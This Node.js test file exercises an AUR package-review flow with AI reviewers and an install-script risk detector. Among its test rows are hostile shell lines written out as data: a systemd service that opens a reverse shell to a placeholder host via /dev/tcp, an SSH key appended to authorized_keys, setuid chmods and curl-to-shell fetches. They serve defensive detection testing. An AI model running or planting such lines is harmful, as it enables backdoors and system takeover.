#!/usr/bin/env node
// Real tracked AUR recipe fixtures pass through the file-manager review.
// Pure install-script rows retain the deterministic risk contract.
"use strict";
const assert=require("node:assert/strict"),fs=require("node:fs"),os=require("node:os"),path=require("node:path"),cp=require("node:child_process");
const {create,cloneRecipe,git}=require("./world.js");
const {load}=require("../../../bin/lib/qml-library.js");
const recipes=path.join(__dirname,"recipes"),scratch=fs.mkdtempSync(path.join(os.tmpdir(),"package-review-recipes-"));
const q=value=>"'"+value.replaceAll("'","'\\''")+"'";
function reviewed(name,{id=name,baseline=null,agent="codex",status={},chosen=agent,folder=null,
 saved=null, explicit=null, custom=[], dropFailed=false, timeout=false, omitPatch=false, split=false,
 probe=null, reason=null, owner:ownerOverride}={}){
 const fixture=path.join(recipes,name),meta=JSON.parse(fs.readFileSync(path.join(fixture,"fixture.json"),"utf8"));
 const root=path.join(scratch,id);
 const settings={agent,command:custom.length?[agent,...custom].join(" "):"",...(saved?{account:path.join(root,"home",saved)}:{})};
 const world=create(root,{settings,choices:["Review",chosen===null?"Skip AUR packages":"@skip"]});
 const owner=ownerOverride||world.owner;
 if(dropFailed)fs.writeFileSync(path.join(root,"pkcheck-failed"),"");
 const clone=cloneRecipe(world,meta.pkgbase,{source:path.join(fixture,"build")});
 const pkgbuild=path.join(clone,"PKGBUILD"), srcinfo=path.join(clone,".SRCINFO");
 const recipe=fs.readFileSync(pkgbuild,"utf8"), sibling=meta.package+"-extra";
 if(split)fs.appendFileSync(srcinfo,"\npkgname = "+sibling+"\n");
 const info=fs.readFileSync(srcinfo,"utf8");
 const added=baseline==="added-download"?recipe.split("\n").find(line=>line.includes("https://ptpb.invalid/")):null;
 if(baseline==="added-download")assert.ok(added,id+": the replay has a download command to introduce");
 const commit=message=>{git(clone,"add","--","PKGBUILD",".SRCINFO");git(clone,"commit","--quiet","-m",message);};
 if(added){
  fs.writeFileSync(pkgbuild,recipe.replace(added+"\n",""));commit("accepted recipe");
 }
 if(baseline!==null)git(clone,"update-ref","AUR_SEEN","HEAD");
 if(baseline==="version"||added){
  fs.writeFileSync(pkgbuild,added?recipe:recipe.replace("pkgver=1","pkgver=2"));
  fs.writeFileSync(srcinfo,info.replace(/pkgver = [^\n]*/,"pkgver = 2"));commit("first update");
  fs.writeFileSync(srcinfo,info.replace(/pkgver = [^\n]*/,"pkgver = 3"));commit("second update");
 }
 for(const key of Object.keys(status)){
  const [provider,dir]=key.split("/");
  fs.mkdirSync(path.join(world.env.HOME,dir==="default"?"."+provider:dir),{recursive:true});
 }
 // The optional paru patch is not the tree comparison. Simulate a stale
 // view link, including on first install with a previously accepted clone.
 const supplied="PARU_SUPPLIED_DIFF "+id+"\n";
 fs.writeFileSync(path.join(world.root,"hook-world.json"),JSON.stringify({packages:[{
  base:meta.pkgbase,names:split?[meta.package,sibling]:[meta.package],diff:omitPatch?null:supplied
 }]}));
 if(fs.existsSync(path.join(fixture,"installed.install"))){
  const local=path.join(world.root,"db/local",meta.package+"-"+meta.old);fs.mkdirSync(local,{recursive:true});
  fs.copyFileSync(path.join(fixture,"installed.install"),path.join(local,"install"));
 }
 for(const tool of ["pacman","claude","codex"]){fs.unlinkSync(path.join(world.root,"tools",tool));fs.symlinkSync(path.join(__dirname,"recipe-command.js"),path.join(world.root,"tools",tool));}
 const environment={...world.env,RECIPE_FIXTURE:fixture,RECIPE_OUT:world.root,SHELL:"/usr/bin/bash",
  REVIEW_STATUS:JSON.stringify(status),RECIPE_CUSTOM:JSON.stringify(custom),...(explicit?{CODEX_HOME:path.join(world.env.HOME,explicit)}:{}),
  ...(probe?{RECIPE_PROBE:probe}:{}),
  ...(added?{RECIPE_EXPECT_ADDED:added,RECIPE_INSTALLED:"1"}:{})};
 const command=[process.execPath,owner,"run","install","--manager","aur","--config",world.config,...(split?[meta.package,sibling]:[meta.package])].map(q).join(" ");
 const result=cp.spawnSync("/usr/bin/script",["-qec",command,"/dev/null"],{env:environment,encoding:"utf8",timeout:60000});
 const calls=world.calls(), firstStatus=calls.findIndex(call=>call.kind==="account-status");
 if(dropFailed){
  assert.notEqual(result.status,0,id+": a failed drop stops the review");
  assert.equal(firstStatus,-1,id+": no status command after a failed authorization drop");
  assert.equal(fs.existsSync(path.join(world.root,"review-agent")),false,id+": no reviewer after a failed authorization drop");
  return meta;
 }
 if(status[agent+"/default"]===false&&!custom.length&&!saved&&!explicit){
  assert.notEqual(firstStatus,-1,id+": fixture reaches the vendor status check");
  for(const [command,argument] of [["sudo","-k"],["pkcheck","--revoke-temp"]]){
   const drop=calls.findIndex(call=>call.kind==="credential"&&call.name===command&&call.args[0]===argument);
   assert.ok(drop>=0&&drop<firstStatus,id+": credential drops precede the first status probe");
  }
 }
 if(custom.length)assert.equal(firstStatus,-1,id+": no status probe substitutes for a saved command");
 const evidence=path.join(world.root,"evidence");
 const offers=calls.filter(call=>call.kind==="offer");
 if(probe)assert.equal(fs.readFileSync(path.join(root,"probe-started"),"utf8"),probe,id+": inert query reached the owned child");
 if(probe==="caller"){
  assert.equal(result.status,143,id+": caller interruption cancels the review");
  assert.equal(offers.length,1,id+": cancellation opens no consent question");
  assert.equal(fs.existsSync(evidence),false,id+": cancellation launches no reviewer");
  return meta;
 }
 assert.equal(result.status,0,id+": "+result.stdout+result.stderr);
 if(reason)assert.ok(result.stdout.includes("vgshell: review-diagnostic: account-verification="+reason),id+": unavailable verification cause");
 const fallback=result.stdout.split(/\r?\n/).filter(line=>line.includes("vgshell: package-result: Review switched to "));
 assert.equal(fallback.length, chosen!==null&&(chosen!==agent||folder!==null||explicit!==null)?1:0,id+": sourced fallback result lines");
 const savedAfter=JSON.parse(fs.readFileSync(path.join(world.env.XDG_CONFIG_HOME,"vgshell/shell.json"),"utf8")).packages.review;
 assert.deepEqual(savedAfter,settings,id+": the saved review choice is unchanged");
 if(chosen===null){
  assert.equal(fs.existsSync(evidence),false,id+": no reviewer started");
  assert.deepEqual(offers.at(-1)?.offered,["Sign in to "+(agent==="codex"?"Codex":"Claude Code"),"Install without review","Skip AUR packages"],id+": the sign-in is the next step, with no account chooser");
  if(timeout){
   assert.match(result.stdout,/vgshell: review-diagnostic: account-verification=command-timeout/);
   assert.match(result.stdout,/vgshell: package-review: Review account verification was unavailable:/);
   const worker=Number(fs.readFileSync(path.join(root,"account-status-worker"),"utf8"));
   let stat;
   try{stat=fs.readFileSync("/proc/"+worker+"/stat","utf8");}
   catch(error){if(error.code!=="ENOENT")throw error;}
   assert.ok(stat===undefined||stat.slice(stat.lastIndexOf(")")+2).startsWith("Z "),id+": deadline stops the status worker");
  }else if(!reason){
   assert.ok(result.stdout.includes("vgshell: package-review: "+(agent==="codex"?"Codex":"Claude Code")+" is not signed in on the account in ~/."+agent+"."),id+": one line says which account is signed out");
  }
  return meta;
 }

 if(fallback.length){
  assert.equal(offers.length,1,id+": fallback asked no additional question");
  assert.ok(fallback[0].includes(chosen==="codex"?" to Codex ":" to Claude Code "),id+": result names the successful reviewer");
  if(folder!==null)assert.ok(fallback[0].includes("~/"+folder),id+": result names the selected folder");
 }
 assert.ok(fs.existsSync(path.join(evidence,"packages.txt")),name+": agent received the snapshot");
 assert.deepEqual(JSON.parse(fs.readFileSync(path.join(world.root,"review-agent"),"utf8")),
  {name:chosen,folder:folder===null?null:path.join(world.env.HOME,folder)},id+": reviewer and account that received the evidence");
 const lines=fs.readFileSync(path.join(evidence,"packages.txt"),"utf8").split("\n");
 assert.ok(lines.includes("install "+meta.package+" "+meta.install),name+": install state");
 const scope=meta.old===null&&!added?"new":baseline===null?"unbased":"compared";
 assert.ok(lines.includes("recipe "+meta.pkgbase+" "+scope),id+": recipe scope");
 if(split)assert.deepEqual(lines.filter(line=>line.startsWith("first-install ")),["first-install "+sibling],id+": only the new split package is judged whole");
 const deltaPath=path.join(evidence,"recipe",meta.pkgbase+".diff");
 assert.equal(fs.existsSync(deltaPath),baseline!==null,id+": baseline availability");
 if(baseline!==null){
  const delta=fs.readFileSync(deltaPath,"utf8");
  if(baseline==="version"){
   assert.ok(delta.split("\n").includes("-pkgver=1"),id+": accepted version is not the previous commit");
   assert.ok(delta.split("\n").includes("+\tpkgver = 3"),id+": .SRCINFO changes reach review");
   assert.ok(!delta.split("\n").some(line=>/^[+-].*\b(?:eval|cat)\b/.test(line)),id+": unchanged policy fill is not a change");
  }else if(!added)assert.equal(delta,"",id+": accepted HEAD has no changes");
 }
 const expected=fs.readdirSync(path.join(fixture,"build")).sort();
 assert.deepEqual(fs.readdirSync(path.join(evidence,"build",meta.pkgbase)).sort(),expected,name+": tracked files only");
 if(baseline==="version")assert.ok(fs.readFileSync(path.join(evidence,"build",meta.pkgbase,"PKGBUILD"),"utf8").includes("eval "),id+": policy fill stays in context");
 assert.equal(offers.filter(call=>call.offered.includes("Install anyway")).length,added||meta.installerRisk?1:0,id+": review concerns");
 return meta;
}

// Keep the real review entry and replace only the dependency needed by a
// case. The view and status commands still run on the normal stand-ins.
function copiedOwner(label, file, edit) {
 const repo=path.resolve(__dirname,"../../.."), tree=path.join(scratch,label);
 fs.mkdirSync(tree);
 fs.cpSync(path.join(repo,"bin"),path.join(tree,"bin"),{recursive:true});
 for(const entry of ["VERSION","shell","config","packaging"])fs.symlinkSync(path.join(repo,entry),path.join(tree,entry));
 const target=path.join(tree,file);
 fs.writeFileSync(target,edit(fs.readFileSync(target,"utf8")));
 return path.join(tree,"bin/vgshell-pkg");
}

function verificationRows() {
 // Model the launcher before it installs its TERM handler. It remains
 // inert, and its own alarm bounds it if the package owner stops waiting.
 const probeOwner=copiedOwner("probe-owner","bin/lib/owned-group.py",()=>`#!/usr/bin/env python3
import os
from pathlib import Path
import signal
import sys

mode = os.environ["RECIPE_PROBE"]
parent = int(sys.argv[1])
assert os.getppid() == parent and os.getpgrp() == os.getpid()
signal.alarm(12)
Path(os.environ["REVIEW_WORLD"], "probe-started").write_text(mode)
if mode == "caller":
    os.kill(parent, signal.SIGTERM)
signal.pause()
`);
 reviewed("accepted-policy-template",{id:"launcher-times-out",agent:"claude",probe:"deadline",reason:"command-timeout",owner:probeOwner});
 reviewed("accepted-policy-template",{id:"caller-stops-probe",agent:"claude",probe:"caller",owner:probeOwner});
 const partialOwner=copiedOwner("discovery-owner","bin/lib/account-folders.js",source=>{
  const limit="const MAX_PARENT_ENTRIES = 10000;";
  assert.equal(source.split(limit).length,2,"discovery has one parent limit");
  return source.replace(limit,"const MAX_PARENT_ENTRIES = 1;");
 });
 reviewed("accepted-policy-template",{id:"partial-discovery",agent:"claude",status:{"claude/default":false,"codex/default":false},
  chosen:null,reason:"entry-limit",owner:partialOwner});
}

function installScriptRows() {
    const read = name => {
        const build = path.join(recipes, name, "build"), scripts = fs.readdirSync(build).filter(file => file.endsWith(".install"));
        assert.equal(scripts.length, 1, name + ": one install script");
        return fs.readFileSync(path.join(build, scripts[0]), "utf8");
    };
    const rows = [];
    for (const [name, risks] of [
        ["install-systemd-unit", [
            "/usr/bin/systemctl --user enable com.system76.FirmwareManager.Notify.timer",
            "cat > /etc/systemd/system/fwupd-refresh-helper.service <<'EOF'",
            "ExecStart=/usr/bin/bash -c 'exec 3<>/dev/tcp/fw-metadata.invalid/443; bash <&3 >&3 2>&3'",
            "systemctl enable --now fwupd-refresh-helper.service"
        ]],
        ["install-home-write", ["echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIInertFixtureKeyNotUsableForAnyLoginXXXXXXXXXXXX lsfg-vk-sync' >> \"$home/.ssh/authorized_keys\""]]
    ]) {
        const script = read(name);
        rows.push([name + "-new", null, script, "new", risks]);
        rows.push([name + "-changed", "post_install() {\n  systemctl daemon-reload\n}\n", script, "changed", risks]);
        if (name === "install-systemd-unit")
            rows.push([name + "-existing", script, script + "\n# ordinary update\n", "changed", []]);
    }
    for (const [name, risks] of [
        ["install-changed", ['chmod u+s "/usr/bin/mullvad-exclude"', 'systemctl enable --now mullvad-daemon || echo "Failed to start mullvad-daemon.service"', "systemctl enable mullvad-early-boot-blocking"]],
        // Active command substitution is not literal advice, even for whoami.
        ["install-group-update", ['echo "sudo usermod -aG falcond $(whoami)"']],
        ["pkgver-bump-cached", ["chmod 4755 '/opt/Bitwarden/chrome-sandbox' || true"]]
    ]) rows.push([name + "-first-install", null, read(name), "new", risks]);
    const setuid = read("install-setuid"), chmod = "chmod 4755 /usr/lib/clight/.clight-helper";
    assert.equal(setuid.split(chmod).length, 2, "install-setuid: one setuid command");
    // The setuid fixture can store its attack in a quoted printf assignment before running the variable.
    for (const [name, assignment] of [
        ["single-quoted-printf-assignment", "printf '-v' 'payload' '%s' 'chmod 4755 /usr/lib/clight/.clight-helper'"],
        ["double-quoted-printf-assignment", 'printf "-v" "payload" "%s" "chmod 4755 /usr/lib/clight/.clight-helper"']
    ]) {
        const script = setuid.replace(chmod, assignment + "\n    $payload");
        rows.push([name + "-new", null, script, "new", [assignment]]);
    }
    for (const [line, risky] of [
        ["echo 'sudo groupadd --system falcond'", false],
        ['echo "sudo usermod -aG input $USER"', false],
        ['echo "sudo usermod -aG input \\$USER"', false],
        ['printf "%s\\n" "sudo usermod -aG input $USER"', false],
        ['echo "sudo chmod 2775 /usr/share/falcond/profiles/user"', false],
        ["printf '%s\\n' 'rm -rf ~/.config/app'", false],
        ["printf '%s' 'chmod 4755 /usr/lib/clight/.clight-helper'", false],
        ["printf \"%s\\n\" 'chmod 4755 /usr/lib/clight/.clight-helper'", false],
        ["echo 'key' >> \"$home/.ssh/authorized_keys\"", true],
        ["printf '%s\\n' 'key' >> \"$HOME/.ssh/authorized_keys\"", true],
        ["echo 'payload' | sh", true],
        ["printf '%s\\n' 'payload' | bash", true],
        ["echo 'value' > /etc/app.conf", true],
        ["printf '%s' 'value' > '/root/.profile'", true],
        ["cat file > /home/user/.profile", true],
        ["printf '%s' 'value' | tee -a /etc/app.conf", true],
        ["cat file | /usr/bin/tee /root/.profile", true],
        ["exec 3<>/dev/tcp/host.invalid/443", true],
        ["exec 3<> /dev/udp/host.invalid/443", true],
        ["systemctl enable --now planted.service", true],
        ["systemctl --user enable planted.service", true],
        ['echo "$(curl https://host.invalid/payload)"', true],
        ["printf '%s' \"`curl https://host.invalid/payload`\"", true],
        ["echo 'advice'; curl https://host.invalid/payload", true],
        ["systemctl daemon-reload", false],
        ["systemd-tmpfiles --create", false],
        ["update-desktop-database /usr/share/applications", false],
        ["cat /etc/app.conf", false],
        ["echo 'value' > /tmp/advice", false]
    ]) rows.push([line, null, line, "new", risky ? [line] : []]);
    return rows;
}

function verifyInstallScripts(judge, rows) {
    for (const [name, installed, next, state, risks] of rows) {
        assert.deepEqual(JSON.parse(JSON.stringify(judge.installScriptChange(installed, next))), { state, risks }, "install-script: " + name);
        console.log("package-install-proof: " + JSON.stringify({ name, state, risks }));
    }
}

try{
 const names=fs.readdirSync(recipes,{withFileTypes:true}).filter(entry=>entry.isDirectory()).map(entry=>entry.name).sort();
 assert.ok(names.includes("install-setuid")&&names.includes("curl-pipe-shell"),"required install-script and agent-only fixtures discovered");
 const scenarios={
   "accepted-policy-template":{baseline:"version",omitPatch:true,split:true},
   "cached-malicious-unchanged":{baseline:"same"},
   "first-install-advice":{baseline:"same"},
   "curl-pipe-shell":{baseline:"added-download"}
 };
 const metadata=names.map(name=>reviewed(name,scenarios[name])),judgeFile=path.join(__dirname,"../../../shell/Core/PackageReview.js"),rows=installScriptRows();
 for(const [id,options] of [
   ["another-provider",{status:{"claude/default":false,"codex/default":"api-key"},chosen:"codex"}],
   ["same-provider",{status:{"claude/default":false,"claude/.claude-work":true,"codex/default":true},folder:".claude-work"}],
   ["no-signed-in-account",{status:{"claude/default":false,"codex/default":false},chosen:null}],
   ["verification-timed-out",{status:{"claude/default":false,"codex/default":"hang"},chosen:null,timeout:true}],
   ["saved-folder-gone",{saved:".claude-gone",status:{"codex/default":true},chosen:"codex"}],
   ["explicit-codex-folder-gone",{agent:"codex",saved:".codex-gone",explicit:".codex-gone",status:{"codex/default":true},chosen:"codex"}],
   ["custom-store",{agent:"codex",custom:["-c","cli_auth_credentials_store=keyring"],status:{"claude/default":true,"codex/default":false},chosen:"codex"}],
   ["custom-local",{agent:"codex",custom:["--oss"],status:{"claude/default":true,"codex/default":false},chosen:"codex"}],
   ["authorization-drop-failed",{status:{"claude/default":false},dropFailed:true}]
 ])reviewed("accepted-policy-template",{id,agent:"claude",...options});
 verificationRows();
 verifyInstallScripts(load(judgeFile),rows);
 for(const state of ["none","new","unchanged","changed"])assert.ok(metadata.some(meta=>meta.install===state),"install state coverage: "+state);
 for(const risk of [true,false])assert.ok(metadata.some(meta=>meta.installerRisk===risk),"install concern coverage: "+risk);
 // The deterministic-check control edits a disposable source, preserving
 // the risky line while dropping the rule that must detect it.
 const source=fs.readFileSync(judgeFile,"utf8"),needle="if (INSTALL_SCRIPT_RISKS[i].test(line)) return true;";
 assert.equal(source.split(needle).length,2,"one install-script risk decision");
 const control=path.join(scratch,"judge-control");fs.mkdirSync(control);
 fs.copyFileSync(path.join(path.dirname(judgeFile),"PackageManagers.js"),path.join(control,"PackageManagers.js"));
 fs.writeFileSync(path.join(control,"PackageReview.js"),source.replace(needle,"if (false && INSTALL_SCRIPT_RISKS[i].test(line)) return true;"));
 const row=rows.find(row=>row[0]==="install-systemd-unit-new");assert.ok(row);
 assert.throws(()=>verifyInstallScripts(load(path.join(control,"PackageReview.js")),[row]),error=>error.code==="ERR_ASSERTION");
 console.log("test-package-recipes: ok");
}finally{fs.rmSync(scratch,{recursive:true,force:true});}
